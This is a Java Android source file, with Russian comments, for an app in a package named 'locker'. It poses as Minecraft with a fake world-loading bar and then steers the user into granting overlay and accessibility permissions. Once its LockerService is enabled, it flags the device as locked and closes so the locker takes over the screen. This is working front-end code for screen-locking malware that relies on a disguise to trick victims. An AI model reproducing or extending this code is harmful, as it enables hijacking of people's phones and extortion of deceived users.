package com.example.locker;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;

public class MainActivity extends Activity {
    private boolean checkOverlay = true;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF3C8527);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("MINECRAFT");
        title.setTextSize(40);
        title.setTextColor(0xFFFFFFFF);
        title.setGravity(Gravity.CENTER);

        Button btnPlay = new Button(this);
        btnPlay.setText("ИГРАТЬ");
        btnPlay.setTextSize(20);
        
        layout.addView(title);
        layout.addView(btnPlay);
        setContentView(layout);

        btnPlay.setOnClickListener(v -> {
            layout.removeAllViews();
            TextView loadingText = new TextView(this);
            loadingText.setText("Загрузка мира... 0%");
            loadingText.setTextSize(24);
            loadingText.setTextColor(0xFFFFFFFF);
            loadingText.setGravity(Gravity.CENTER);

            ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
            progressBar.setMax(100);
            progressBar.setProgress(0);

            layout.addView(loadingText);
            layout.addView(progressBar);

            Handler handler = new Handler();
            final int[] progress = {0};

            Runnable runnable = new Runnable() {
                @Override
                public void run() {
                    if (progress[0] < 100) {
                        progress[0] += 5;
                        progressBar.setProgress(progress[0]);
                        loadingText.setText("Загрузка мира... " + progress[0] + "%");
                        handler.postDelayed(this, 100);
                    } else {
                        loadingText.setText("Запуск...");
                        handler.postDelayed(() -> checkPermissions(), 1000);
                    }
                }
            };
            handler.post(runnable);
        });
    }

    // Автоматическая проверка и выдача разрешений
    private void checkPermissions() {
        // 1. Проверяем Оверлей (поверх окон)
        if (!Settings.canDrawOverlays(this)) {
            checkOverlay = true;
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        } else {
            // 2. Если оверлей есть, проверяем Спец. возможности
            checkOverlay = false;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        // Когда пользователь возвращается из настроек, проверяем, что он включил
        if (!checkOverlay) {
            // Если вернулся из спец. возможностей и всё включил
            if (isAccessibilityServiceEnabled()) {
                LockerService.isLocked = true;
                // Закрываем приложение, чтобы сработал локер
                finishAffinity(); 
            }
        }
    }

    // Проверка, включена ли наша служба
    private boolean isAccessibilityServiceEnabled() {
        String service = getPackageName() + "/" + LockerService.class.getCanonicalName();
        String enabledServices = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return enabledServices != null && enabledServices.contains(service);
    }
}
